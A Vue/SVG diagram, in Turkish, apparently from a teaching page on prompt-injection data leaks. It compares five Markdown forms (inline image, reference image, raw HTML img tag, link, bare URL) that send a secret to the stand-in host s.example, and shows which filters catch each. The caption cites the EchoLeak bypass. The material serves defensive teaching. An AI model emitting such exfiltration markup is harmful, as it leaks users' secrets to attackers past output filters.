<template>
  <DiagramFrame caption="Aynı veri sızdırma, Markdown'ın beş farklı yazımıyla. Yalnızca satır içi görselleri süzen bir filtre, öteki yazımları kaçırır; EchoLeak olayında atlanan yazım referans biçimiydi. Bu sayfadaki markdown_temizle fonksiyonu ilk dört yazımı ele alır, çıplak adresleri ise ele almaz. Bu yüzden asıl denetim render katmanında yapılmalıdır.">
    <svg viewBox="0 0 720 300" role="img" aria-labelledby="pee15-title pee15-desc">
      <title id="pee15-title">Veri sızdıran Markdown yazımları ve süzgeçler</title>
      <desc id="pee15-desc">Beş satırlık bir tablo. Her satırda bir yazım, türü, isteğin ne zaman yapıldığı ve iki süzgecin onu yakalayıp yakalamadığı yer alır. Satır içi görsel iki süzgeçte de yakalanır. Referans görsel, ham HTML görsel etiketi ve bağlantı yalnızca bu sayfadaki süzgeçte yakalanır. Çıplak adres iki süzgeçte de yakalanmaz.</desc>

      <text class="t-sm t-b t-start" x="20" y="24">Modelin yazdığı</text>
      <text class="t-sm t-b" x="445" y="24">istek</text>
      <text class="t-xs t-b" x="565" y="18">satır içi</text>
      <text class="t-xs t-b" x="565" y="32">görsel süzgeci</text>
      <text class="t-xs t-b" x="662" y="18">bu sayfadaki</text>
      <text class="t-xs t-b" x="662" y="32">süzgeç</text>
      <rect class="n-danger" x="20" y="44" width="360" height="40" rx="6" />
      <text class="t-xs t-mono t-start t-on-danger" x="32" y="57">![](https://s.example/p?v=GIZLI)</text>
      <text class="t-xs t-start t-on-danger" x="32" y="74">satır içi görsel</text>
      <text class="t-xs t-muted" x="445" y="64">otomatik istek</text>
      <text class="t-lg t-tip" x="565" y="64">✓</text>
      <text class="t-lg t-tip" x="662" y="64">✓</text>
      <rect class="n-danger" x="20" y="92" width="360" height="40" rx="6" />
      <text class="t-xs t-mono t-start t-on-danger" x="32" y="105">![x][1]  …  [1]: https://s.example/p?v=GIZLI</text>
      <text class="t-xs t-start t-on-danger" x="32" y="122">referans görsel</text>
      <text class="t-xs t-muted" x="445" y="112">otomatik istek</text>
      <text class="t-lg t-danger" x="565" y="112">✗</text>
      <text class="t-lg t-tip" x="662" y="112">✓</text>
      <rect class="n-danger" x="20" y="140" width="360" height="40" rx="6" />
      <text class="t-xs t-mono t-start t-on-danger" x="32" y="153">&lt;img src="https://s.example/p?v=GIZLI"&gt;</text>
      <text class="t-xs t-start t-on-danger" x="32" y="170">ham HTML</text>
      <text class="t-xs t-muted" x="445" y="160">otomatik istek</text>
      <text class="t-lg t-danger" x="565" y="160">✗</text>
      <text class="t-lg t-tip" x="662" y="160">✓</text>
      <rect class="n-warn" x="20" y="188" width="360" height="40" rx="6" />
      <text class="t-xs t-mono t-start t-on-warn" x="32" y="201">[Tıklayın](https://s.example/p?v=GIZLI)</text>
      <text class="t-xs t-start t-on-warn" x="32" y="218">bağlantı</text>
      <text class="t-xs t-muted" x="445" y="208">tıklanınca</text>
      <text class="t-lg t-danger" x="565" y="208">✗</text>
      <text class="t-lg t-tip" x="662" y="208">✓</text>
      <rect class="n-ghost" x="20" y="236" width="360" height="40" rx="6" />
      <text class="t-xs t-mono t-start" x="32" y="249">https://s.example/p?v=GIZLI</text>
      <text class="t-xs t-start" x="32" y="266">çıplak adres</text>
      <text class="t-xs t-muted" x="445" y="256">bazı arayüzlerde</text>
      <text class="t-lg t-danger" x="565" y="256">✗</text>
      <text class="t-lg t-danger" x="662" y="256">✗</text>
    </svg>
  </DiagramFrame>
</template>
